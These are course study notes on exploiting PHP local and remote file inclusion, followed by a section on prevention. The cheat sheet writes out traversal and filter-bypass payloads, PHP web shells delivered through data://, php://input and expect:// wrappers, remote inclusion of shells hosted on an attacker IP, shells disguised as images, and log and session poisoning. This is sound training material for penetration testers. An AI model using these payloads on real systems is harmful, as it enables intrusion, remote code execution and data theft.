---
title: "File Inclusion"
description: "CPTS field notes for HTB Academy module 20, File Inclusion: condensed concepts, exact commands and a cheat sheet."
---

## Overview
Covers Local File Inclusion (LFI) and Remote File Inclusion (RFI) end-to-end: how a page that dynamically includes a file based on user input (e.g., `?language=en.php`) can be abused to read arbitrary local files, traverse the filesystem, bypass various filters/protections, and ultimately escalate to Remote Code Execution via PHP wrappers, RFI, uploaded malicious files, or poisoning logs/sessions with attacker-controlled PHP code. Closes with automated scanning/fuzzing techniques and a full defender-side prevention section.

## Key Concepts
- **LFI root cause**: a file-inclusion function (`include`/`require` in PHP, or equivalents in Node/Java/.NET) is called with user-controlled input, letting an attacker substitute an arbitrary path instead of the intended file. A key distinction across these functions: some only **read** file content, others also **execute** it (critical for RCE), and some additionally allow **remote URLs**.
- **Path traversal** (`../`): walk out of the intended directory to reach arbitrary files like `/etc/passwd`. Verbose PHP errors (when enabled) leak the exact string passed to `include()`, which is a useful oracle during testing: e.g. revealing that a directory prefix is silently prepended to your input.
- **Filename Prefix bypass**: if the app prepends a fixed directory before your parameter (e.g. `include("lang_" . $_GET['language'])`), a plain `../../../etc/passwd` produces an invalid path (`lang_../../../etc/passwd`); prefixing your payload with a leading `/` (`/../../../etc/passwd`) can still land you at root since the prefix becomes irrelevant once an absolute-looking traversal starts.
- **Appended Extension**: if the app appends `.php` to your input, you're normally restricted to including PHP files only: still useful for source disclosure via filters (below); legacy bypasses existed (path truncation, null bytes) but are obsolete on modern PHP.
- **Second-Order LFI**: the payload isn't delivered directly through the vulnerable parameter but is first stored somewhere else (e.g. an avatar-filename field tied to `/profile/$username/avatar.png`) and only triggers LFI later when that stored value is used in a file-inclusion call elsewhere in the app. Developers often sanitize the obvious direct parameter (`?page=`) while overlooking indirect, stored inputs: same exploitation techniques apply once you find the trigger point.
- **Non-recursive filter bypass**: a naive `str_replace('../', '', $input)` filter runs only once, not recursively: so `....//` becomes `../` after a single pass, restoring the traversal. Variants: `..././`, `..../`, or extra slashes (`....////`).
- **Encoding bypass**: URL-encode `.`/`/` (`%2e%2e%2f`) to slip past filters that blacklist raw traversal characters but decode before reaching the vulnerable function; double-encoding can defeat filters that decode twice.
- **Approved-path bypass**: if a regex restricts inclusion to a specific directory prefix (e.g. `^\./languages/.+$`), start your payload with that approved prefix and then traverse back out (`./languages/../../../../etc/passwd`): combinable with encoding/recursive bypasses if multiple filters stack.
- **Path Truncation (obsolete, PHP `<5.3`/5.4)**: old PHP had a 4096-char string length limit and stripped trailing `/.`/multiple slashes: a ~2048-repetition `./` payload starting with a non-existent directory could truncate an appended `.php` extension off the end.
- **Null Byte (obsolete, PHP `<5.5`)**: appending `%00` terminated the C-style string early, stripping anything after it (including an appended `.php`): not exploitable on modern PHP.
- **PHP Filters: source disclosure**: `php://filter/read=convert.base64-encode/resource=<file>` reads a PHP file as base64-encoded text instead of executing it; the single most useful LFI-to-source-disclosure technique, since normally-executed PHP (e.g. `config.php`) renders empty/blank via plain inclusion. Fuzz for PHP files first (`ffuf ... FUZZ.php`, scanning ALL status codes including 301/302/403 since LFI bypasses normal access restrictions), then base64-dump and decode each to harvest credentials/config and discover further file references to chase.
- **PHP Wrappers: RCE**: before attempting these, confirm `allow_url_include = On` by reading `php.ini` (`/etc/php/X.Y/apache2/php.ini` or `fpm/php.ini`) via the base64 filter and grepping it.
  - `data://text/plain;base64,<payload>`: include base64-encoded inline PHP directly; most universal.
  - `php://input`: same idea but payload is sent as **POST body** (needs the vulnerable code path to accept POST; use `$_REQUEST` instead of `$_GET` if you need the `&cmd=` GET param too, otherwise hardcode the command).
  - `expect://<command>`: directly executes shell commands without needing a web-shell payload at all; requires the (uncommon, manually-installed) `expect` PHP extension; confirm via grepping php.ini for `extension=expect`, but must still test live since the directive being present doesn't guarantee the extension loaded successfully.
- **RFI (Remote File Inclusion)**: occurs when the vulnerable function also supports fetching remote URLs. Almost every RFI is also an LFI (same function), but not every LFI is RFI: the function may lack remote-URL support, you may not control the full scheme (`http://`), or server config may block it (`allow_url_include` off is the default in modern PHP). Verify by first including a **local loopback** URL (`http://127.0.0.1:80/index.php`) to rule out firewall/WAF interference before trying your own infra; and never include the vulnerable page itself (recursive inclusion = DoS). Hosting options for the malicious script: HTTP (`python3 -m http.server`, preferred, common ports 80/443 more likely whitelisted through egress filtering), FTP (`pyftpdlib`, useful if HTTP is blocked; supports `ftp://user:pass@IP/shell.php` if anonymous auth is disabled), or **SMB** (`impacket-smbserver`); SMB is notable because on a **Windows** back-end, `allow_url_include` doesn't even need to be enabled, since Windows treats a UNC path (`\\OUR_IP\share\shell.php`) as a normal local file reference; more reliable on the same local network than over the internet.
- **LFI + File Uploads**: if any file-upload feature exists (regardless of whether the upload form itself is vulnerable), you can smuggle PHP code inside an uploaded file and then LFI-include it to execute it: the content executes regardless of extension/content-type once a function with Execute privilege includes it.
  - **Image upload**: craft `shell.gif` starting with real GIF magic bytes (`GIF8`) immediately followed by inline PHP: harmless as a standalone file, dangerous once LFI-included. Find the uploaded path via the rendered `<img src=...>` HTML, or fuzz for it if hidden.
  - **Zip wrapper** (`zip://`): zip a `.php` payload into an archive renamed `shell.jpg`, then include via `zip://<path>%23<innerfile>` (`%23` = URL-encoded `#` separator): not enabled by default, so treat as a fallback; some upload forms still detect zip-by-content-type even with a `.jpg` name.
  - **Phar wrapper** (`phar://`): compile a small PHP script (using `Phar` class methods to embed a web shell as a sub-file) into a `.phar`, rename to `.jpg`, then include via `phar://<path>/<subfile>` (`%2F` encoded): another fallback method, PHP-specific.
  - Image-upload is the most reliable of the three and should be tried first; zip/phar are PHP-only alternates for when it fails.
- **Log/Session Poisoning**: inject PHP code into something the server later reads back as a file via LFI, when the LFI-serving user has read privileges over the target log/session store (varies per server).
  - **PHP Session Poisoning**: session files live at `/var/lib/php/sessions/sess_<PHPSESSID>` (Linux) or `C:\Windows\Temp\` (Windows). Read your own session file via LFI to find a controlled field (e.g. a `page`/`language` value you set via the vulnerable parameter), set that field to URL-encoded inline PHP, then re-include the session file with `&cmd=` to execute: note poisoning is single-use per inclusion since the session file gets overwritten with your next normal request, so for persistence write a permanent webshell or reverse shell from the poisoned shell.
  - **Server Log Poisoning**: Apache/Nginx `access.log`/`error.log` record the `User-Agent` header (fully attacker-controlled) alongside every request. Nginx logs are typically world-readable by low-priv users by default; Apache logs typically require higher privileges (root/adm) unless misconfigured/older. Poison via Burp (modify the `User-Agent` header) or `curl -A '<?php system($_GET["cmd"]); ?>'`, then LFI-include the log path (`/var/log/apache2/access.log` Linux, `C:\xampp\apache\logs\` Windows for Apache; `/var/log/nginx/` Linux, `C:\nginx\log\` Windows for Nginx) with `&cmd=`. Fallback when logs aren't readable: `/proc/self/environ` or `/proc/self/fd/N` (N ≈ 0-50) also reflect the User-Agent on Linux. Be efficient: huge logs can be slow/crash-prone to load repeatedly. Same technique generalizes to any service log you can poison a controlled field into and read via LFI (SSH/FTP/mail logs, etc.).
- **Automated Scanning**: fuzz for hidden/undocumented GET parameters (not just the obvious form-linked ones) with `ffuf` against a parameter-name wordlist: exposed, untested parameters tend to be less secure. Use the `LFI-Jhaddix.txt` wordlist for a quick breadth-first payload/bypass sweep once a vulnerable parameter is confirmed. Fuzz for the webroot path (common Linux/Windows webroot wordlists, combined with enough `../` depth + `/index.php`) when you need absolute paths for uploaded-file inclusion. Fuzz for server config/log file paths (`LFI-WordList-Linux`/`-Windows`, outside SecLists); chase discovered config values (e.g. an `APACHE_LOG_DIR` env-var reference in `apache2.conf` resolved via `envvars`) the same way you'd trace references when doing PHP source-code review. Dedicated LFI tools (LFISuite, LFiFreak, liffy) exist but are largely unmaintained/python2-based; useful for a quick pass, not a long-term reliable solution; manual testing still finds things these miss.
- **Cross-language reference**: the same unsafe-dynamic-inclusion pattern exists in PHP (`include`/`require`/`file_get_contents`/`fopen`), Node.js (`fs.readFile`/`fs.sendFile`/`res.render`), Java (`include`/`import` JSP tags), and .NET (`@Html.Partial`/`@Html.RemotePartial`/`Response.WriteFile`/`include`): same concept, different syntax/capabilities per platform (see function table below).
- **Prevention: avoid user input in inclusion functions**: best fix is to never pass user-controlled input into any file-inclusion function/API directly; where that's architecturally infeasible, use a strict whitelist (DB table, case-match script, or static JSON map) that translates a safe user-supplied key into the actual file path, with a default fallback for anything unmatched.
- **Prevention: directory traversal**: prefer a language/framework built-in like PHP's `basename()` to strip any path info down to just the filename (tradeoff: breaks any legitimate need to traverse subdirectories). Hand-rolled traversal filters are risky; e.g. Bash's `?`/`*` wildcards can stand in for `.` in some shell contexts in ways a custom PHP filter won't anticipate, so if the app ever shells out (`system()`), a custom sanitizer can be bypassed via that edge case even though it looks airtight in pure PHP. A safer custom approach: recursively strip `../` in a loop (`while(substr_count($input,'../',0)) { $input = str_replace('../','',$input); }`) rather than a single pass.
- **Prevention: server configuration**: globally disable remote inclusion (`allow_url_fopen = Off`, `allow_url_include = Off` in PHP); restrict the app to its web root via `open_basedir = /var/www` in php.ini, or (more commonly today) containerize with Docker; disable risky modules/extensions like `expect`.
- **Prevention: WAF**: tools like ModSecurity offer a permissive/logging-only mode to tune rules without risking false-positive blocks of legitimate traffic; valuable as an early-warning signal even before going to full blocking mode. Hardening's real goal isn't "unhackable," it's extending detection time against the industry-average (FireEye M-Trends 2020: ~30 days to detect a breach); continue monitoring logs and retest after any zero-day drops for a related framework (Struts, Rails, Django, etc.), since hardening often still generates distinctive logs even when an exploit succeeds.

## Tools & Commands
Official module cheatsheet, extended with commands demonstrated across all 11 sections:

### Local File Inclusion - basics

```
/index.php?language=/etc/passwd                                                                    # basic LFI
/index.php?language=../../../../etc/passwd                                                          # LFI with path traversal
/index.php?language=/../../../etc/passwd                                                            # LFI with name prefix trick
/index.php?language=./languages/../../../../etc/passwd                                              # LFI staying within an "approved" path prefix
```

### LFI Bypasses

```
/index.php?language=....//....//....//....//etc/passwd                                              # bypass naive single-pass ../ stripping
/index.php?language=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%65%74%63%2f%70%61%73%73%77%64                # bypass filters via URL encoding (encodes ../../../../etc/passwd)
/index.php?language=non_existing_directory/../../../etc/passwd/./././. [repeat ~2048 times]           # bypass appended extension via path truncation (obsolete on modern PHP)
echo -n "non_existing_directory/../../../etc/passwd/" && for i in {1..2048}; do echo -n "./"; done     # generate the above truncation payload
/index.php?language=../../../../etc/passwd%00                                                        # bypass appended extension via null byte (obsolete on modern PHP >= 5.3.4)
```

### PHP Filters - source code disclosure

```
ffuf -w /opt/useful/seclists/Discovery/Web-Content/directory-list-2.3-small.txt:FUZZ -u http://SERVER_IP:PORT/FUZZ.php   # fuzz for available PHP pages
/index.php?language=php://filter/read=convert.base64-encode/resource=config                          # read PHP source (not execute) via base64 filter wrapper
echo 'PD9waHAK...SNIP...' | base64 -d                                                                  # decode captured source code
```

### Checking allow_url_include / expect

```
curl "http://SERVER_IP:PORT/index.php?language=php://filter/read=convert.base64-encode/resource=../../../../etc/php/7.4/apache2/php.ini"   # read PHP config via LFI (apache) -- or fpm/php.ini for Nginx
echo 'W1BIUF0K...SNIP...' | base64 -d | grep allow_url_include                                         # check allow_url_include = On/Off
echo 'W1BIUF0K...SNIP...' | base64 -d | grep expect                                                    # check for extension=expect
```

### Remote Code Execution - PHP Wrappers

```
echo '<?php system($_GET["cmd"]); ?>' | base64                                                          # base64-encode a basic PHP web shell
/index.php?language=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8%2BCg%3D%3D&cmd=id   # RCE via data:// wrapper
curl -s -X POST --data '<?php system($_GET["cmd"]); ?>' "http://SERVER_IP:PORT/index.php?language=php://input&cmd=id"   # RCE via php://input wrapper (payload in POST body)
curl -s "http://SERVER_IP:PORT/index.php?language=expect://id"                                        # RCE via expect:// wrapper (if the expect extension is loaded)
```

### Remote File Inclusion (RFI)

```
/index.php?language=http://127.0.0.1:80/index.php                                                      # verify RFI safely via local loopback first
echo '<?php system($_GET["cmd"]); ?>' > shell.php && sudo python3 -m http.server LISTENING_PORT         # host a web shell via HTTP (preferred, common ports less likely firewalled)
/index.php?language=http://OUR_IP:LISTENING_PORT/shell.php&cmd=id                                       # include the remote PHP shell (needs allow_url_include on)
sudo python -m pyftpdlib -p 21                                                                          # host a web shell via FTP (fallback if HTTP blocked)
/index.php?language=ftp://OUR_IP/shell.php&cmd=id                                                       # include via ftp:// scheme
curl 'http://SERVER_IP:PORT/index.php?language=ftp://user:pass@OUR_IP/shell.php&cmd=id'                 # with FTP auth if anonymous is disabled
impacket-smbserver -smb2support share $(pwd)                                                             # host a web shell via SMB (Windows targets -- bypasses allow_url_include)
/index.php?language=\\OUR_IP\share\shell.php&cmd=whoami                                                 # include via UNC path
```

### LFI + Upload

```
echo 'GIF8<?php system($_GET["cmd"]); ?>' > shell.gif                                                   # malicious "image" with valid GIF8 magic bytes + embedded PHP
/index.php?language=./profile_images/shell.gif&cmd=id                                                   # RCE via LFI-including the uploaded "image"
echo '<?php system($_GET["cmd"]); ?>' > shell.php && zip shell.jpg shell.php                            # malicious ZIP archive disguised as a .jpg
/index.php?language=zip://./profile_images/shell.jpg%23shell.php&cmd=id                                 # RCE via zip:// wrapper (note: %23 = # separator)
php --define phar.readonly=0 shell.php && mv shell.phar shell.jpg                                       # malicious PHAR archive disguised as a .jpg (shell.php builds it via the Phar class)
/index.php?language=phar://./profile_images/shell.jpg%2Fshell.txt&cmd=id                                # RCE via phar:// wrapper
```

### Log / Session Poisoning

```
/index.php?language=/var/lib/php/sessions/sess_nhhv8i0o6ua4g88bkdl9u1fdsd                               # read PHP session file contents
/index.php?language=%3C%3Fphp%20system%28%24_GET%5B%22cmd%22%5D%29%3B%3F%3E                             # poison the session (URL-encoded PHP payload, e.g. as a tracked value)
/index.php?language=/var/lib/php/sessions/sess_nhhv8i0o6ua4g88bkdl9u1fdsd&cmd=id                        # RCE via the now-poisoned session file
echo -n "User-Agent: <?php system(\$_GET['cmd']); ?>" > Poison && curl -s "http://SERVER_IP:PORT/index.php" -H @Poison   # poison the web server access log via a malicious User-Agent header
curl -s "http://SERVER_IP:PORT/index.php" -A '<?php system($_GET["cmd"]); ?>'                           # equivalent, simpler poisoning via curl -A
/index.php?language=/var/log/apache2/access.log&cmd=id                                                  # RCE via the now-poisoned access log
/index.php?language=/proc/self/environ                                                                  # fallback User-Agent reflection point if logs aren't readable
```

### Fuzzing

```
ffuf -w /opt/useful/SecLists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ -u 'http://SERVER_IP:PORT/index.php?FUZZ=value'   # fuzz for the vulnerable parameter name
ffuf -w /opt/useful/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt:FUZZ -u 'http://SERVER_IP:PORT/index.php?language=FUZZ'                   # fuzz known LFI payloads/paths
ffuf -w /opt/useful/SecLists/Discovery/Web-Content/default-web-root-directory-linux.txt:FUZZ -u 'http://SERVER_IP:PORT/index.php?language=../../../../FUZZ/index.php'   # fuzz for the webroot path
ffuf -w ./LFI-WordList-Linux:FUZZ -u 'http://SERVER_IP:PORT/index.php?language=../../../../FUZZ'                                    # fuzz server configuration/log file paths
```

### Prevention (defender-side code patterns)

```
basename($input)                                                                                        # PHP: strip to filename-only, defeats traversal (but can't enter subdirs)
while(substr_count($input, '../', 0)) { $input = str_replace('../', '', $input); };                     # PHP: recursive ../ stripping (handles nested bypass attempts)
allow_url_fopen = Off / allow_url_include = Off                                                          # php.ini: globally disable remote file inclusion
open_basedir = /var/www                                                                                  # php.ini: restrict file access to the web root
```

## File Inclusion Functions by Language (reference table)
| Language | Function | Reads content | Executes | Remote URL support |
|---|---|---|---|---|
| PHP | `include()`/`include_once()` | Yes | Yes | Yes (if `allow_url_include`) |
| PHP | `require()`/`require_once()` | Yes | Yes | No |
| PHP | `file_get_contents()` | Yes | No | Yes |
| PHP | `fopen()`/`file()` | Yes | No | No |
| Node.js | `fs.readFile()` | Yes | No | No |
| Node.js | `fs.sendFile()` | Yes | No | No |
| Node.js | `res.render()` | Yes | Yes | No |
| Java | `include` | Yes | No | No |
| Java | `import` | Yes | Yes | Yes |
| .NET | `@Html.Partial()` | Yes | No | No |
| .NET | `@Html.RemotePartial()` | Yes | Yes | Yes |
| .NET | `Response.WriteFile()` | Yes | No | No |

## Enumeration
Fuzz for the vulnerable parameter name (not just linked form fields), then fuzz LFI payload lists (`LFI-Jhaddix.txt`) and webroot/config/log wordlists to confirm traversal depth, discover useful files/paths, and locate uploaded-file directories and server config/log locations to target.

## Exploitation / Technique Walkthrough
1. Confirm LFI with a basic traversal to `/etc/passwd` (or OS-equivalent); check verbose errors (if present) for path-prefix clues.
2. If filtered, try bypasses in order: nested traversal (`....//`) -> URL/double encoding -> approved-path-prefix combination -> (legacy targets only) path truncation / null byte.
3. Use `php://filter/convert.base64-encode` to read application source code (often reveals more injection points, credentials, or secrets): fuzz for PHP files first, including non-200 status codes.
4. Check `allow_url_include` (and `expect` extension presence) via the php.ini read, to know which RCE paths are viable.
5. Escalate to RCE via the first available path: RFI (verify via loopback first, then host via HTTP/FTP/SMB) -> PHP wrapper (`data://`/`php://input`/`expect://`) -> LFI+Upload (image/zip/phar) -> log/session poisoning (last resort, noisier, needs read privilege on the target log).
6. If no direct parameter is vulnerable, consider Second-Order LFI: look for stored values (filenames, profile fields) that later get fed into an inclusion call elsewhere.

## Privilege Escalation Notes
LFI/RFI-achieved RCE lands a web-server-user shell (e.g. `www-data`); from there, standard **Linux Privilege Escalation** (25) / **Windows Privilege Escalation** (26) techniques apply.

## Cheat Sheet / Quick Reference
- Always try `php://filter/convert.base64-encode/resource=<file>` to read source code safely before anything riskier.
- Check `allow_url_include` via LFI-reading php.ini before assuming RFI/`php://input` is viable.
- RFI only works if `allow_url_include` is on (rare in modern default PHP configs): except on **Windows** targets, where SMB UNC-path inclusion bypasses that requirement entirely.
- LFI+Upload (malicious image) is the most reliable RCE path when any upload feature exists; zip/phar wrappers are PHP-only fallbacks.
- Log poisoning via User-Agent is a reliable fallback when no upload feature exists, but is noisy (visible in logs), needs read privilege on the log (Apache logs often require elevated perms; Nginx usually doesn't), and depends on knowing/guessing the log file path: `/proc/self/environ` is a fallback reflection point.
- Don't overlook Second-Order LFI: a sanitized direct parameter doesn't mean the app is safe if another stored field (uploaded filename, profile data) reaches the same inclusion function unsanitized.

## Related HTB Machines / Labs
- Module's own Skills Assessment: Sumace Consulting Gmbh web app pentest: a newly added job-application form is the hinted point of interest, chaining discovery (fuzzing) -> LFI confirmation -> source read -> RCE escalation.

## Gotchas & Lessons Learned
- Null-byte and path-truncation bypasses are obsolete on modern PHP (>= 5.3.4/5.5): don't waste time on them against a current target; know them for legacy/CTF-style boxes only.
- `zip://` wrapper syntax uses `%23` (URL-encoded `#`) as the in-archive path separator: easy to get wrong and silently fail.
- A custom traversal sanitizer that looks airtight in pure PHP can still be bypassed if the app ever shells out to Bash, since Bash's `?`/`*` wildcards can match `.` in ways PHP's own string functions won't: prefer framework-native functions like `basename()` over hand-rolled filters.
- `allow_url_include` being enabled doesn't guarantee a vulnerable function actually supports remote URLs: always verify RFI live with a safe loopback test before relying on it.
- A PHP config directive like `extension=expect` being present doesn't guarantee the extension actually loaded at runtime: test the wrapper live (`expect://id`) rather than trusting the config alone.
